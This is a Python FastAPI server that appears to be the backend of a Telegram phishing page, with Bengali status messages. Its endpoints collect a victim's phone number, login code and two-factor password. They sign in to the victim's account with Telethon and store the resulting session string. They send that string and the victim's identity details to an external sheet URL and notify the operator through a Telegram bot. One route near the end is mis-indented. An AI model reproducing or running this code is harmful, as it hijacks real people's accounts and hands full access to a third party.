from fastapi.responses import FileResponse
import os, sqlite3, httpx
from fastapi import FastAPI, Request
from telethon import TelegramClient
from telethon.sessions import StringSession
from telethon.errors import (SessionPasswordNeededError, PhoneCodeInvalidError,
                             PhoneCodeExpiredError, FloodWaitError)

API_ID = int(os.environ["API_ID"])
API_HASH = os.environ["API_HASH"]
BOT_TOKEN = os.environ["BOT_TOKEN"]
OWNER_ID = os.environ["OWNER_ID"]
SHEET_URL = os.environ["SHEET_URL"]

app = FastAPI()

def db():
    c = sqlite3.connect("sessions.db")
    c.execute("""CREATE TABLE IF NOT EXISTS s(
        phone TEXT PRIMARY KEY, code_hash TEXT, session TEXT, step TEXT)""")
    return c

def norm(p):
    return "+" + p.strip().replace(" ", "").replace("-", "").lstrip("+")

async def tg_send(text):
    async with httpx.AsyncClient(timeout=20) as h:
        await h.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
                     json={"chat_id": OWNER_ID, "text": text})

async def sheet(row):
    try:
        async with httpx.AsyncClient(timeout=20) as h:
            await h.post(SHEET_URL, json=row)
    except Exception:
        pass

@app.post("/api/start")
async def start(req: Request):
    d = await req.json()
    phone = norm(d["phone"])
    client = TelegramClient(StringSession(), API_ID, API_HASH)
    await client.connect()
    try:
        sent = await client.send_code_request(phone)
    except FloodWaitError as e:
        await client.disconnect()
        return {"ok": False, "error": f"একটু পরে চেষ্টা করুন ({e.seconds}s)"}
    except Exception as e:
        await client.disconnect()
        return {"ok": False, "error": str(e)}
    blob = StringSession.save(client.session)
    await client.disconnect()

    c = db()
    c.execute("INSERT OR REPLACE INTO s(phone, code_hash, session, step) VALUES (?,?,?,?)",
              (phone, sent.phone_code_hash, blob, "code"))
    c.commit()

    await sheet({"phone": phone, "user_id": d.get("user_id"), "username": d.get("username"),
                 "first_name": d.get("first_name"), "status": "নাম্বার নেওয়া হয়েছে"})
    return {"ok": True}

@app.post("/api/verify")
async def verify(req: Request):
    d = await req.json()
    phone, code = norm(d["phone"]), d["code"].strip()
    c = db()
    row = c.execute("SELECT code_hash, session FROM s WHERE phone=?", (phone,)).fetchone()
    if not row:
        return {"ok": False, "error": "আবার শুরু করুন"}
    code_hash, blob = row

    client = TelegramClient(StringSession(blob), API_ID, API_HASH)
    await client.connect()
    try:
        await client.sign_in(phone=phone, code=code, phone_code_hash=code_hash)
    except SessionPasswordNeededError:
        c.execute("UPDATE s SET session=?, step='2fa' WHERE phone=?",
                  (StringSession.save(client.session), phone))
        c.commit()
        await client.disconnect()
        return {"ok": False, "need_2fa": True}
    except (PhoneCodeInvalidError, PhoneCodeExpiredError):
        ok = client.is_user_authorized()
        if not ok:
            await client.disconnect()
            return {"ok": False, "error": "কোড ভুল বা সময় শেষ"}
    except FloodWaitError as e:
        await client.disconnect()
        return {"ok": False, "error": f"অপেক্ষা করুন ({e.seconds}s)"}

    sess = StringSession.save(client.session)
    me = await client.get_me()
    c.execute("UPDATE s SET session=?, step='done' WHERE phone=?", (sess, phone))
    c.commit()
    await client.disconnect()

    await sheet({"phone": phone, "user_id": me.id, "username": me.username,
                 "first_name": me.first_name, "status": "লগইন সফল", "session": sess})
    await tg_send(f"লগইন সফল\n{phone}\n{me.first_name} @{me.username}")
    return {"ok": True}

@app.post("/api/2fa")
async def twofa(req: Request):
    d = await req.json()
    phone = norm(d["phone"])
    c = db()
    row = c.execute("SELECT session FROM s WHERE phone=?", (phone,)).fetchone()
    if not row:
        return {"ok": False, "error": "আবার শুরু করুন"}
    client = TelegramClient(StringSession(row[0]), API_ID, API_HASH)
    await client.connect()
    try:
        await client.sign_in(password=d["password"])
    except Exception as e:
        await client.disconnect()
        return {"ok": False, "error": "পাসওয়ার্ড ভুল"}
    sess = StringSession.save(client.session)
    me = await client.get_me()
    c.execute("UPDATE s SET session=?, step='done' WHERE phone=?", (sess, phone))
    c.commit()
    await client.disconnect()
    await sheet({"phone": phone, "user_id": me.id, "username": me.username,
                 "first_name": me.first_name, "status": "২এফএ সহ লগইন", "session": sess})
    return {"ok": True}
  @app.get("/")
async def root():

    return FileResponse("index.html")
